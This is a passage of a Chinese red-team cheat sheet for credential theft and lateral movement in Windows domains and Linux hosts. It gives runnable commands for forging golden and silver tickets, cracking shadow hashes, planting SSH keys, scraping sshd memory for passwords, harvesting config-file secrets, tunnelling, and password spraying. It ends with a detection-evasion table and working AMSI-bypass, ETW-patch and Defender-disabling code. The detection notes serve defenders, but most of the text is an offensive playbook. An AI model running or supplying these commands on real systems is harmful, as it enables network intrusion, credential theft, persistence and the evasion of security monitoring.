**读回**：`nxc` 命中显示 `[+] [DOM]\user:[NTLM] (Pwn3d!)`；`Rubeus asktgt` 成功输出 `base64(ticket.kirbi)`，`/ptt` 直接注入当前会话；`sekurlsa::pth` 会弹出新进程，在**那个**进程里再跑工具才带凭据。
**检测**：**4624** type 3 NTLM 登录（`Authentication Package: NTLM`，域账户正常情况下应用 Kerberos —— 这是 PtH 核心指纹）、**4776**（NTLM 凭据校验，来自非该账户常用主机）、`LmCompatibilityLevel` 与 NTLM 审计；OtH 则表现为 **4768** 加密类型 `0x17`（RC4）+ 缺少正常预认证时序 —— `/opsec` 主要降低的是客户端侧噪音，服务端仍看得到 RC4。
**清理**：PtH/OtH 不落盘；清理当前会话票据：
```powershell
klist purge
Rubeus.exe purge
```
```bash
kdestroy   # Linux 侧
```

### 3.9 票据传递（PTT / 黄金票据 / 白银票据）

```bash
# ── 伪造黄金票据（需 krbtgt NTLM 或 AES256 + 域 SID）──
ticketer.py -nthash [KRBTGT_NTLM] -domain-sid S-1-5-21-1111111111-2222222222-3333333333 \
  -domain [DOM] administrator
ticketer.py -aesKey <KRBTGT_AES256> -domain-sid S-1-5-21-... -domain [DOM] \
  -user-id 500 -groups 512,513,518,519,520 administrator
# 使用
export KRB5CCNAME=/tmp/administrator.ccache
secretsdump.py -k -no-pass [DC].[DOM] -just-dc-ntlm
psexec.py -k -no-pass [DOM]/administrator@[TGT].[DOM]

# ── 白银票据（需目标服务的机器账户 hash）──
ticketer.py -nthash [MACHINE_NTLM] -domain-sid S-1-5-21-... -domain [DOM] \
  -spn cifs/[TGT].[DOM] administrator
```

```powershell
# ── [目标/攻击机] Rubeus 注入与导出 ──
Rubeus.exe ptt /ticket:<base64_kirbi>
Rubeus.exe ptt /ticket:C:\Windows\Temp\ticket.kirbi
Rubeus.exe triage
Rubeus.exe dump /service:krbtgt /nowrap
Rubeus.exe klist
Rubeus.exe purge
# mimikatz
mimikatz # kerberos::ptt ticket.kirbi
mimikatz # kerberos::golden /user:administrator /domain:[DOM] /sid:S-1-5-21-... /krbtgt:[NTLM] /ptt
mimikatz # kerberos::list /export
```

**前置**：黄金票 = `krbtgt` 的 NTLM/AES256 + 域 SID（`whoami /user` 或 `Get-ADDomain`）；白银票 = 目标服务所在机器账户的 NTLM；PTT 需要 `SeTcbPrivilege`（管理员）或当前用户会话可写 LSA。
**读回**：`ticketer.py` 输出 `> Saving ticket in administrator.ccache`；`klist` 里出现 `krbtgt/[DOM]@[DOM]` 且 `Valid Until` 是 10 年（黄金票默认）→ 明显异常；`secretsdump -k` 成功即票据可用。
**检测**：**4769** 使用不存在/不匹配的账户、票据生命周期异常（>10h 且非续期）、**4624** type 3 Kerberos 但 `Logon GUID` 为空、**4672** 普通用户拿到 `SeDebugPrivilege` 等特殊权限；域控侧 `Kerberos` 审计日志 4768/4769 的 `Ticket Options` 与 PAC 校验失败（`KDC_ERR_TGT_REVOKED` 出现在 krbtgt 重置后）。
**清理**：
```powershell
klist purge
Rubeus.exe purge
```
```bash
kdestroy; rm -f /tmp/*.ccache
```
**事后**：若黄金票已生效，处置必须 **krbtgt 重置两次**（间隔 ≥ 10 小时，覆盖最大票据寿命）。

---

## 四、Linux / Unix

### 4.1 `/etc/shadow` 离线破解 + SSH key 复用

```bash
# 读 shadow（root 或 shadow 组 / 有 CAP_DAC_READ_SEARCH）
cat /etc/shadow
# 合并成 unshadow 格式
unshadow /etc/passwd /etc/shadow > hashes.txt
# 破解
hashcat -m 1800 hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
# 常见格式识别
# $6$ = sha512crypt (1800) / $5$ = sha256crypt (7400) / $y$ = yescrypt (需要 john jumbo) / $1$ = md5crypt (500)
hashcat -m 1800 hashes.txt rockyou.txt
hashcat -m 7400 hashes.txt rockyou.txt
```

```bash
# SSH 私钥复用 + 植入
ls -la ~/.ssh/ ; cat ~/.ssh/id_rsa ; cat ~/.ssh/authorized_keys ; cat ~/.ssh/known_hosts
chmod 600 id_rsa && ssh -i id_rsa user@[TGT]
# 从私钥提取公钥（免密码验证）
ssh-keygen -y -f id_rsa > id_rsa.pub

# 植入自己的公钥（持久化）
ssh-keygen -t ed25519 -f ./k -N ""
mkdir -p <WORKDIR>/.ssh && chmod 700 <WORKDIR>/.ssh
echo "ssh-ed25519 AAAAC3Nza... attacker@kali" >> <WORKDIR>/.ssh/authorized_keys
chmod 600 <WORKDIR>/.ssh/authorized_keys
chown -R user:user <WORKDIR>/.ssh
ssh -i ./k user@[TGT]

# sshd 允许 root 密码登录（快速开门）
sed -i 's/^#*PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config
sed -i 's/^#*PasswordAuthentication.*/PasswordAuthentication yes/' /etc/ssh/sshd_config
systemctl restart sshd
```

**前置**：`/etc/shadow` 需 root（或 `shadow` 组成员、`getcap` 到 `cap_dac_read_search` 的二进制）；SSH 私钥需该用户读权限；写 `authorized_keys` 需对应用户或 root。
**读回**：`$6$rounds=...$salt$hash` 结构；hashcat 解出后直接 `ssh user@host`；`authorized_keys` 里已有 `ssh-rsa AAAA...` 说明该主机被其他团队/自动化接管，注意撞车。
**检测**：`/var/log/auth.log` 的 `Accepted publickey`（新指纹）+ `sshd` 会话；`auditd` 规则监控 `authorized_keys` 写入（`-w /home/*/.ssh/authorized_keys -p wa`）；`last`/`lastlog` 异常来源 IP；`/etc/passwd` 变更（新 UID 0 账户）。
**清理**：
```bash
sed -i '/attacker@kali/d' <WORKDIR>/.ssh/authorized_keys
userdel -r backdoor 2>/dev/null
# 恢复 sshd 配置并重启前先确认不会断连
```

### 4.2 Linux 内存抓取（`mimipenguin` / `3snake` / `gcore`）

```bash
# mimipenguin：从内存里捞 gnome-keyring / ssh-agent 等明文
sudo python3 mimipenguin.py
sudo python3 mimipenguin.py -d /tmp/mimi.dump
# 输出示例
# [SYSTEM - GNOME]  user:Passw0rd!

# 3snake：hook sshd/sudo 抓登录口令（需 root + 可 ptrace）
echo 0 > /proc/sys/kernel/yama/ptrace_scope
./3snake -f /tmp/3snake.log
./3snake -f /tmp/3snake.log -a        # 自动跟随子进程
tail -f /tmp/3snake.log

# gcore dump sshd（老式但有效）
gcore -o /tmp/sshd.core $(pgrep -x sshd | head -1)
strings -a /tmp/sshd.core | grep -iE "password|passwd" | head
# gdb 方式（无 gcore 时）
gdb -p $(pgrep -x sshd | head -1) -batch -ex "gcore /tmp/sshd.core" -ex detach
# 直接读进程内存（root + ptrace_scope=0）
dd if=/proc/$(pgrep -x sshd | head -1)/mem bs=1M skip=0 count=200 of=/tmp/mem.bin 2>/dev/null
strings -a /tmp/mem.bin | grep -i password
```

**前置**：root（读 `/proc/<pid>/mem` 需 `ptrace` 能力，容器内常被 `CAP_SYS_PTRACE` 限制）；`3snake` 需要目标进程用 PAM 且能被 ptrace。
**读回**：`mimipenguin` 打印 `[SYSTEM - GNOME] user:password`；`3snake.log` 里 `sshd` 段直接是 `user:pass`；`strings` 命中 `password=`/`PASS:` 即成功。
**检测**：`auditd` 的 `ptrace` 规则（`-a always,exit -F arch=b64 -S ptrace -k ptrace_attach`）、`/proc/<pid>/mem` 打开事件；EDR for Linux 监控 `process_vm_readv`/`ptrace`；`gcore` 进程名与 core 文件落地（`/var/lib/systemd/coredump` 或 cwd）。
**清理**：
```bash
rm -f /tmp/sshd.core /tmp/mem.bin /tmp/mimi.dump /tmp/3snake.log
echo 1 > /proc/sys/kernel/yama/ptrace_scope
```

### 4.3 配置文件里的明文凭据

```bash
# 一把梭扫描
grep -rInE "password|passwd|pwd|secret|token|api[_-]?key" \
  ~/.bash_history ~/.zsh_history ~/.my.cnf ~/.pgpass ~/.netrc \
  ~/.aws/credentials ~/.aws/config ~/.docker/config.json ~/.git-credentials \
  ~/.npmrc ~/.pypirc ~/.config/ 2>/dev/null | head -100

cat ~/.bash_history | grep -iE "mysql|psql|ssh |curl .*-u |docker login|aws "
cat ~/.my.cnf            # [client] user= / password=
cat ~/.pgpass            # host:port:db:user:pass
cat ~/.netrc             # machine x login y password z
cat ~/.aws/credentials   # [default] aws_access_key_id / aws_secret_access_key
cat ~/.docker/config.json | jq -r '.auths | to_entries[] | .key + " " + (.value.auth // "")'
# docker auth 是 base64(user:pass)
jq -r '.auths[].auth' ~/.docker/config.json | base64 -d
cat ~/.git-credentials   # https://user:token@git.example.com
cat ~/.mysql_history     # 历史执行的 SQL，含 CREATE USER ... IDENTIFIED BY 'xxx'

# 系统级
grep -rInE "password|username" /etc/fstab                      # CIFS 挂载口令
cat /etc/openvpn/*.conf 2>/dev/null | grep -i "auth-user-pass"
grep -rIn "PASSWORD=" /etc/environment /etc/default/* 2>/dev/null
cat /etc/kubernetes/admin.conf 2>/dev/null | grep -i "client-key-data\|token"
find / -name "wp-config.php" -o -name ".env" -o -name "config.php" 2>/dev/null | head -50
```

**前置**：读文件即得；`/etc/fstab` 的 CIFS 凭据可跨主机复用（同一 NAS 账号往往全域通用）。
**读回**：`.pgpass` 五段格式最后一段是明文；`.docker/config.json` 的 `auth` base64 解码即 `user:pass`（常是 registry 全权限）；`.aws/credentials` 配 `aws sts get-caller-identity` 验证 + `aws s3 ls` 探权限。
**检测**：`auditd` 文件读规则（`-w /home -p r`）、`bash` 命令历史本身（`HISTFILE` 写入）；云凭据使用会在 CloudTrail 留 `GetCallerIdentity`/`ListBuckets` 事件，源 IP 与历史不符是告警点。
**清理**：不改配置文件（改了会被发现且破坏业务）；清理自己在 `~/.bash_history` 里新增的行。

### 4.4 内网穿透（SOCKS / sshuttle / chisel / ligolo-ng）

```bash
# ── SSH 动态转发（最隐蔽，全流量走 22）──
ssh -D 1080 -N -f user@[JUMP]
ssh -D 1080 -N -f -o "ProxyCommand=nc -X 5 -x 127.0.0.1:1080 %h %p" user@[JUMP]
# 本地/远程端口转发
ssh -L 127.0.0.1:3389:[TGT]:3389 -N -f user@[JUMP]
ssh -R 8080:127.0.0.1:80 -N -f user@[VPS]
# 配置 proxychains 使用
echo "socks5 127.0.0.1 1080" >> /etc/proxychains4.conf
proxychains4 -q nxc smb 10.10.10.0/24 -u user -p pass

# ── sshuttle（无需 root 在目标，自动路由整个网段）──
sshuttle -r user@[JUMP] 10.10.10.0/24
sshuttle -r user@[JUMP] 10.10.10.0/24 --dns
sshuttle -r user@[JUMP] 0.0.0.0/0 -x [JUMP]

# ── chisel（HTTP 隧道，绕 DPI 好）──
# 攻击机
./chisel server -p 8080 --reverse --socks5
# 目标（socks5 反向）
./chisel client 10.10.10.50:8080 R:socks
# 单端口反向
./chisel client 10.10.10.50:8080 R:3389:127.0.0.1:3389
# 正向（目标开 server，攻击机连）
./chisel server -p 9999 --socks5
./chisel client 10.10.10.20:9999 socks

# ── ligolo-ng（TUN 网卡，最接近真实路由）──
# 攻击机
sudo ip tuntap add user $(whoami) mode tun ligolo && sudo ip link set ligolo up
./proxy -selfcert -laddr 0.0.0.0:11601
# 目标
./agent -connect 10.10.10.50:11601 -ignore-cert
# 控制台（新版本 0.6+）
[Agent : user@host] » interface_create --name ligolo
[Agent : user@host] » interface_add_route --name ligolo --route 10.10.10.0/24
[Agent : user@host] » tunnel_start --tun ligolo
# 控制台（老版本 0.5）
» session → » iface → » start
```

**前置**：SSH 需要可用凭据/私钥且 22 出站；chisel 只需任意一个能出站的 TCP 端口（80/443 伪装）；ligolo 需目标能执行二进制（静态编译，无依赖）；`ssh -D` 目标需允许 `AllowTcpForwarding`。
**读回**：`ssh -D` 成功无输出（`-f` 后台），`ss -lntp | grep 1080` 确认监听；chisel 输出 `session established`；ligolo 的 `agent` 连上后攻击机出现 `Agent joined`，`interface_create` 后 `ip a | grep ligolo` 看到网卡。
**检测**：`sshd` 的 `AllowTcpForwarding` 使用会留 `session opened for local port forwarding`（auth.log 的 `channel` 记录）；chisel/ligolo 是静态 Go 二进制，EDR 看文件哈希与 `--selfcert`/`-ignore-cert` 参数；网络侧 TUN 流量表现为异常长连接 + 大流量到单端口。
**清理**：
```bash
pkill -f "chisel client"; pkill -f "agent -connect"
rm -f /tmp/chisel /tmp/agent
sudo ip link del ligolo
```

---

## 五、拿回来的 hash 怎么打

### 5.1 hashcat 模式速查

```bash
# 模式对照（左 hashcat -m，右 john --format）
# 1000   NTLM                          nt
# 3000   LM                            lm
# 2100   DCC2 / MSCache v2             mscash2
# 1100   DCC1 / MSCache v1             mscash
# 13100  Kerberoast (TGS-REP RC4)      krb5tgs
# 19700  Kerberoast (TGS-REP AES256)   krb5tgs
# 18200  AS-REP (RC4)                  krb5asrep
# 19800  AS-REP (AES256)               krb5asrep
# 5600   NetNTLMv2                     netntlmv2
# 5500   NetNTLMv1                     netntlm
# 22000  WPA-PBKDF2-PMKID+EAPOL        wpapsk
# 1800   sha512crypt ($6$)             sha512crypt
# 7400   sha256crypt ($5$)             sha256crypt
# 500    md5crypt ($1$)                md5crypt
# 3200   bcrypt ($2*$)                 bcrypt
# 100    SHA1                          raw-sha1

hashcat -m 1000   ntlm.txt      /usr/share/wordlists/rockyou.txt -O -w 4
hashcat -m 13100  kerb.txt      /usr/share/wordlists/rockyou.txt -r rules/best64.rule
hashcat -m 18200  asrep.txt     /usr/share/wordlists/rockyou.txt
hashcat -m 5600   netntlmv2.txt /usr/share/wordlists/rockyou.txt
hashcat -m 22000  wifi.hc22000  /usr/share/wordlists/rockyou.txt
hashcat -m 2100   dcc2.txt      /usr/share/wordlists/rockyou.txt
hashcat -m 1800   shadow.txt    /usr/share/wordlists/rockyou.txt

# 已破解回显 / 导出
hashcat -m 1000 ntlm.txt --show
hashcat -m 1000 ntlm.txt -o cracked.txt
```

**前置**：GPU（NTLM 现代卡 100+ GH/s；Kerberoast RC4 约 1/4；AES256 慢一个数量级；bcrypt 极慢）。
**读回**：`Recovered........: 12/40 (30.00%)` + `hash:plain`；`Status: Exhausted` 表示字典跑完未命中 → 换规则/掩码。
**检测**：离线，无目标侧日志。
**清理**：`rm -f hashcat.potfile cracked.txt`（potfile 会长期保留明文，是取证金矿）。

### 5.2 密码喷洒（先看锁定策略）

```bash
# 第一步：读域密码策略（爆破前必做，否则锁全网）
nxc smb [DC] -u user -p 'pass' --pass-pol
crackmapexec smb [DC] -u user -p 'pass' --pass-pol
rpcclient -U 'user%pass' [DC] -c "getdompwinfo"
# 关键字段：Lockout Threshold / Lockout Duration / Lockout Observation Window
# 阈值 0 = 不锁（可放心喷）；阈值 5 = 每轮只能试 4 次，且要等观察窗口过期

# 单口令喷全网（最常用）
nxc smb 10.10.10.0/24 -u users.txt -p 'Spring2026!' --continue-on-success
# 域认证 + 本地认证
nxc smb 10.10.10.0/24 -u users.txt -p 'Spring2026!' -d [DOM] --continue-on-success
nxc smb 10.10.10.0/24 -u administrator -p 'Spring2026!' --local-auth --continue-on-success

# 一用户多口令（小范围，注意锁）
nxc smb [TGT] -u users.txt -p passwords.txt --no-bruteforce --continue-on-success

# 多协议扩散（SMB 被锁也能试 LDAP/WinRM/RDP）
nxc ldap [DC] -u users.txt -p 'Spring2026!' --continue-on-success
nxc winrm 10.10.10.0/24 -u users.txt -p 'Spring2026!' --continue-on-success
nxc rdp 10.10.10.0/24 -u users.txt -p 'Spring2026!' --continue-on-success
nxc mssql 10.10.10.0/24 -u sa -p 'Spring2026!' --continue-on-success
nxc ssh 10.10.10.0/24 -u root -p 'Spring2026!'

# Kerberos 预认证枚举（不触发 4625，只触发 4768）
kerbrute passwordspray -d [DOM] --dc [DC] users.txt 'Spring2026!'
kerbrute userenum -d [DOM] --dc [DC] users.txt
```

**前置**：用户名列表（`ldapsearch`/`nxc --users`/`kerbrute userenum`/`GetNPUsers` 拿到）；已确认锁定阈值；每轮间隔 > 观察窗口。
**读回**：`[+] [DOM]\svc_sql:Spring2026! (Pwn3d!)` = 成功且是管理员；`[+] ... (Guest)` 之类括号是权限级别；`STATUS_LOGON_FAILURE` 是正常失败；`STATUS_ACCOUNT_LOCKED_OUT` = **立刻停手**，说明阈值算错了。
**检测**：**4625**（失败登录，按账户聚合）、**4740**（账户锁定，一旦出现就是硬告警）、**4771**（Kerberos 预认证失败，`kerbrute` 路线）、4624 type 3 成功； honeypot 账户（从不登录却收到尝试）是 SOC 常用诱饵。
**清理**：不解锁自己触发的账户（`Unlock-ADAccount` 会留 4722 记录，且等于自曝）；改口令的账户要评估影响；停掉正在跑的喷洒任务。

### 5.3 规则与掩码

```bash
# ── 规则文件 ──
hashcat -m 1000 ntlm.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 1000 ntlm.txt rockyou.txt -r /usr/share/hashcat/rules/dive.rule
hashcat -m 1000 ntlm.txt rockyou.txt -r /usr/share/hashcat/rules/d3ad0ne.rule
hashcat -m 1000 ntlm.txt rockyou.txt -r /usr/share/hashcat/rules/OneRuleToRuleThemAll.rule
hashcat -m 1000 ntlm.txt rockyou.txt -r /usr/share/hashcat/rules/rockyou-30000.rule
# 规则叠加（先小后大，逐步加）
hashcat -m 1000 ntlm.txt rockyou.txt -r best64.rule -r dive.rule --loopback
# 公司名/年份定制规则（$ 追加、^ 前置、c 首字母大写）
echo 'c$2$0$2$6' > corp.rule
echo 'c$!' >> corp.rule
hashcat -m 1000 ntlm.txt rockyou.txt -r corp.rule

# ── 掩码（-a 3）──
hashcat -m 1000 ntlm.txt -a 3 ?u?l?l?l?d?d?d?d            # Abcd1234
hashcat -m 1000 ntlm.txt -a 3 ?u?l?l?l?l?d?d?d?d          # Abcde1234
hashcat -m 1000 ntlm.txt -a 3 '?u?l?l?l?l?l?d?d?d?d!'     # 10 位 + 末尾 !
hashcat -m 1000 ntlm.txt -a 3 -i --increment-min 6 --increment-max 10 ?u?l?l?l?l?l?d?d?d?d
# 混合（-a 6 字典+掩码 / -a 7 掩码+字典）
hashcat -m 1000 ntlm.txt -a 6 rockyou.txt ?d?d?d?d
hashcat -m 1000 ntlm.txt -a 7 ?d?d?d?d rockyou.txt
# 自定义字符集
hashcat -m 1000 ntlm.txt -a 3 -1 '?u?d' -2 '?l?d' ?1?2?2?2?2?2?2?2
# 会话恢复
hashcat --session corp -m 1000 ntlm.txt rockyou.txt
hashcat --session corp --restore
```

**前置**：先看目标域的密码策略（最小长度/复杂度/历史），掩码据此设计；`rockyou.txt` 解压后 ~1400 万条。
**读回**：`Progress.........: 1234567/14344392 (8.61%)` + `Recovered`；`Speed.#1...: 8500 MH/s` 决定能不能跑大掩码（8 位 `?a?a?a?a?a?a?a?a` 在现代卡上要数小时到数天）。
**检测**：离线无日志；唯一间接信号是「大量 hash 来自同一域」→ 说明前期 DCSync/NTDS 已成功，回到 2.1/2.2 的检测项。
**清理**：`rm -f *.potfile hashcat.log`；`~/.hashcat/sessions/` 里的 restore 文件也含明文进度。

---

## 六、检测与规避对照表

| # | 手法 | 触发的日志 / 事件 ID | EDR 关注点 | 规避动作（Unhook / 直接系统调用 / 禁用 ETW） |
|---|---|---|---|---|
| 1 | `comsvcs.dll MiniDump` | 4688 / Sysmon 1（`comsvcs.dll, MiniDump`）；Sysmon 11（`*.dmp`） | `MiniDumpWriteDump` 调用栈、lsass 句柄 `PROCESS_VM_READ`、`rundll32` 加载非白名单 dll | 换 `nanodump --fork --syscall`；dll 拷到非系统目录；dump 直传内存（命名管道回传，不落盘） |
| 2 | `procdump -ma lsass` | 4688 命令行 `-ma lsass.exe`；Sysmon 11 | procdump PE 内容特征、`-accepteula` 参数、签名主体 Sysinternals | 改名 + 重编译（改 PE 特征）；优先用 1.4 的 `--ssp` 免文件方案 |
| 3 | 任务管理器转储 | Sysmon 11（`lsass.DMP`）；4688 `taskmgr.exe` | 无命令行特征，靠文件路径 + 父进程链；`MiniDumpWriteDump` 导入表 | 转储后立刻改名移除；或改用 VSS 快照取 lsass？不可行 —— 换 1.4 |
| 4 | `nanodump` / PPL 绕过 | Sysmon 8/10（远程线程）；7045（驱动加载）；Sysmon 6（驱动加载） | 跨进程 `CreateRemoteThread`、脆弱驱动句柄、`NtSystemDebugControl` | `--syscall` 走直接系统调用绕用户态 hook；驱动加载用已签名易受攻击驱动并即时卸载 |
| 5 | `lsassy` 远程 | 7045（临时服务）；4624 type 3；445 连接 | 服务名模式、`ADMIN$` 写入、短时间内多主机 SMB | `--method comsvcs_stealth`（不建服务，走 DCOM）；限速（`--threads 1`），分批打 |
| 6 | `reg save` hive | 4688（`reg save` + `HKLM\SAM`）；Sysmon 11（`*.hive`）；4663（SACL） | 注册表 hive 文件被复制、`config\SAM` 句柄 | 用 `esentutl /vss` 或 VSS 快照；或先 `psexec -s` 到 SYSTEM 直接读 |
| 7 | DPAPI 解密 | 4663（读 `Protect` 目录，需 SACL）；Sysmon 11 | 读 `%APPDATA%\Microsoft\Protect` / `Credentials`；`SharpDPAPI` .NET 加载（Sysmon 7） | 只取文件不现场解（把 `Protect`+`Credentials` 目录整体带走，离线解）；避免在目标上跑 .NET 工具 |
| 8 | Chrome/Edge 凭据 | Sysmon 11（`Login Data`/`Local State`）；4663 | 浏览器 SQLite 被非浏览器进程读取；`v20` App-Bound 需注入 | 只拷文件离线解；`v20` 走 `IElevator` COM（需管理员）而非反射注入 |
| 9 | `cmdkey` / `vaultcmd` | 4688 `cmdkey.exe`/`vaultcmd.exe`；4104（`PasswordVault`/`Get-StoredCredential`） | 命令行含 `listcreds`、PowerShell 脚本块明文 | 用 .NET 反射调用替代 cmdlet（不落 4104 明文）；或离线解 `.vcrd` 文件 |
| 10 | 浏览器/客户端配置 | Sysmon 11（`logins.json`/`key4.db`/`recentservers.xml`）；4688 `reg query` | 读 Mozilla/WinSCP/Navicat 配置目录；`winscppasswd` 进程名 | 全量打包离线解；避免在目标上跑特征明显的公开工具（自编译改名） |
| 11 | 内存字符串 / PS 历史 | Sysmon 11（`ConsoleHost_history.txt`）；4104 | 读 PSReadLine 历史、`strings.exe` 进程 | 用 PowerShell 原生 `Select-String` 替代 `strings.exe`；`pagefile` 走 VSS |
| 12 | 令牌窃取 / Potato | 4688（`spoolsv.exe` → `cmd.exe`）；Sysmon 17/18（命名管道）；4673（特权使用，需审计） | 父子进程链异常、`SeImpersonate` 使用、命名管道 `spoolss`/`lsarpc` 伪造 | 用 `GodPotato -m 3`（换 RPC 方法）；或直接窃取已有高权令牌（`incognito`）不触发 Potato 特征 |
| 13 | DCSync | **4662**（`1131f6ad-...` / `1131f6aa-...`）；4624 type 3；DRSUAPI 流量 | 非 DC 主机发起 DRSUAPI、复制权限使用、`lsadump::dcsync` | 从已控 DC 本地执行（流量不出环）；用 `-just-dc-user` 降低事件量；避开监控窗口 |
| 14 | NTDS.dit 提取 | 4688（`ntdsutil`/`diskshadow`/`vssadmin`）；7036（VSS）；Sysmon 11；ESENT 216/325 | VSS 快照创建、`ntds.dit` 副本、`SeBackupPrivilege` 使用 | 用 `ntdsutil ifm` 而非 `vssadmin create shadow`（后者特征更硬）；或直接 DCSync 不碰磁盘 |
| 15 | Kerberoast | **4769** `0x17`（RC4）；单账户 TGS 洪峰 | RC4 票据请求、SPN 枚举（LDAP 大量读 `servicePrincipalName`） | `Rubeus /rc4opsec`（跳过 AES 账户）；限速、只打目标账户（`-request-user`） |
| 16 | AS-REP Roasting | **4768** 无预认证（`Pre-Auth Type 0`）+ RC4 | 无预认证 AS-REQ 批量、`KRB5KDC_ERR_PREAUTH_REQUIRED` 噪音 | `kerbrute` 单线程低速率；只对已知 `DONT_REQ_PREAUTH` 账户请求 |
| 17 | GPP 密码 | **5145**（`\Policies\...\Groups.xml`）；4661 | SYSVOL 递归遍历、`findstr /S` 对 `\\DOM\SYSVOL` | 精准读单个 `Groups.xml` 而非递归；用 LDAP 拿 GPO 列表后只取目标 GUID |
| 18 | LAPS 读取 | **4662**（`ba33815a-...`）；1644（昂贵 LDAP 查询） | 批量读 `ms-Mcs-AdmPwd`、`LAPSToolkit`/`Get-ADComputer -Properties` 特征 | 单对象读（`Get-LAPSPassword -ComputerName X`）而非 `-Filter *`；用 LDAP 精确 base 查询 |
| 19 | 委派滥用 | **5136**（`msDS-AllowedToActivate`/`AllowedToDelegateTo`）；**4741**（机器账户）；4769 S4U | 非管理员改委派属性、新建 `*$` 账户、`Transited Services` 非空 | RBCD 用已有可控机器账户（不新建）；用完立即 `rbcd clear`；S4U 走 `-altservice` 减少异常 SPN |
| 20 | ADCS ESC1–ESC8 | **4886/4887**（请求/颁发）、**4899/4900**（配置变更）；ESC8 的 IIS `POST /certsrv/certfnsh.asp` | 模板/CA 属性被改、非预期主体申请证书、HTTP 端点 NTLM 认证 | ESC4/ESC7 改完立刻还原（`-configuration old_template.json`）；ESC8 用 `certipy relay` 而非 ntlmrelayx（少一轮 SMB 噪音） |
| 21 | Shadow Credentials | **5136**（`msDS-KeyCredentialLink`）；4768 PKINIT | 普通用户写 KeyCredential、账户突然用证书认证 | 用完 `certipy shadow remove -device-id`；证书有效期设最短 |
| 22 | `psexec.py` | **7045**；4697；Sysmon 13（服务注册表）；Sysmon 1 | 服务 ImagePath 指向 Temp、`PSEXESVC` 名称、`ADMIN$` 写入 | 改 `-service-name` 为系统风格名；或用 3.2/3.4（无服务落地）；`smbexec` 介于两者之间 |
| 23 | `wmiexec.py` | **4688**（`WmiPrvSE.exe` → `cmd.exe`）；5857/5860/5861；Sysmon 11（`__*` 临时文件） | WMI 父进程链、`ADMIN$` 临时文件、`IWbemServices::ExecMethod` | 改 `-share` 到非默认共享；用 `-shell-type powershell` 减少 cmd 父子特征；或走 DCOM |
| 24 | `smbexec.py` | **7045**；4688（`services.exe` → `cmd.exe /Q /c`）；Sysmon 11（`execute.bat`） | 服务 ImagePath 为 `cmd.exe /Q /c`、`__output` 文件 | 用 `-service-name` + `-share` 改写；或直接用 `atexec` |
| 25 | `atexec.py` | **4698**；106/200/201（TaskScheduler）；Sysmon 11（`*.tmp`） | 计划任务创建者、任务动作命令行、随机任务名 | 用已有任务（`schtasks /change`）而非新建；或用 WMI 事件订阅（更隐蔽，但留 5861） |
| 26 | `evil-winrm` | **4103/4104**；**91**（WinRM/Operational）；4624 type 3 + `wsmprovhost.exe` | PowerShell 脚本块明文、WinRM 会话、5985 明文 HTTP | 用 `-S`（5986）加密；脚本用 `-enc` base64（仍被 4104 解出，需 AMSI 绕过）；或改用 SMB 通道 |
| 27 | RDP 劫持 / 影子 | **4778/4779**；4624 type 10/7；**1149**；`tscon.exe` 异常父进程 | `tscon` 由非 `svchost` 拉起、会话重连来源 IP 突变 | 用 `mstsc /shadow` 而非 `tscon`（前者自带审计路径，噪音类别不同）；或直接窃取该用户的 RDP 凭据 |
| 28 | DCOM | **4688**（`mmc.exe`/`dllhost.exe` 父进程 `svchost` → 子 `cmd.exe`）；Sysmon 3 | DCOM 激活 → 进程创建链、135 EPM 查询 | 换 `ShellWindows`（走 explorer 子进程，父子链更自然）；或改用 WMI |
| 29 | PtH / OtH | **4624** type 3 NTLM；**4776**；OtH 额外 **4768** `0x17` | 域账户用 NTLM 认证（正常应 Kerberos）、4776 源主机异常 | `Rubeus asktgt /opsec`（伪装 AS-REQ）；优先 OtH 而非 PtH（Kerberos 比 NTLM 少 4776 噪音）；`runas /netonly` 降本地痕迹 |
| 30 | 票据传递 | **4769** 生命周期异常、**4624** type 3 Kerberos + 空 `Logon GUID`、**4672** 异常特权 | 票据有效期 >10h、PAC 校验失败、`klist` 出现非本机申请票据 | 用 `ticketer -duration 10` 设正常寿命；避免 `-user-id 500` 直接用（改用真实 RID）；白银票优先（不碰 DC） |
| 31 | Linux shadow / SSH | `auth.log` `Accepted publickey`；auditd `authorized_keys` 写入；`last` 异常 | 新 SSH 指纹、`/etc/shadow` 读、`authorized_keys` 修改 | 复用已有私钥（不新增 key）；需要持久化时改 `~/.ssh/config` 而非 `authorized_keys`（更少审计） |
| 32 | Linux 内存 / 配置 | auditd `ptrace`；`/proc/<pid>/mem` 打开；云侧 CloudTrail `GetCallerIdentity` | `ptrace` attach、`gcore`/`process_vm_readv`、AWS/Docker 凭据使用 | 关 `ptrace_scope` 后立刻恢复；云凭据用代理 IP 调用、只做只读枚举 |
| 33 | 隧道（chisel/ligolo） | 长连接 + 单端口大流量；EDR 进程哈希 | 静态 Go 二进制、`--selfcert`/`-ignore-cert`、TUN 设备创建 | 用 `ssh -D`（走 22，混在正常运维流量里）；chisel 走 443 + TLS 伪装；ligolo 用完 `ip link del` |

### 通用规避层（配合上表使用）

```powershell
# ① AMSI 绕过（PowerShell 侧，内存 patch）
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# ② ETW patch：把 EtwEventWrite 首字节改成 ret（0xC3），停掉 .NET/PowerShell 事件
$addr = [System.Runtime.InteropServices.Marshal]::GetProcAddress(
  [System.Runtime.InteropServices.Marshal]::GetModuleHandle('ntdll.dll'),'EtwEventWrite')
[System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xC3),0,[IntPtr]$addr,1)

# ③ Defender 排除（高噪声，仅在已确认可改时用）
Add-MpPreference -ExclusionPath 'C:\Windows\Temp'
Add-MpPreference -ExclusionProcess 'C:\Windows\Temp\tool.exe'
Set-MpPreference -DisableRealtimeMonitoring $true
Set-MpPreference -DisableScriptScanning $true
```

```text
④ Unhook：从 KnownDlls / 磁盘重新映射一份干净 ntdll（SharpUnhooker、InvisibilityCloak、线程池回调加载）
⑤ 直接系统调用：SysWhispers3 / Hell's Gate / Halo's Gate / Tartarus Gate（SSN 动态解析，绕 ntdll 用户态 hook）
⑥ 进程注入：Early Bird APC / Thread Pool / Callback（绕 CreateRemoteThread 监控）；.NET 程序集用 Inline-Execute-Assembly（不落地、不改 AppDomain）
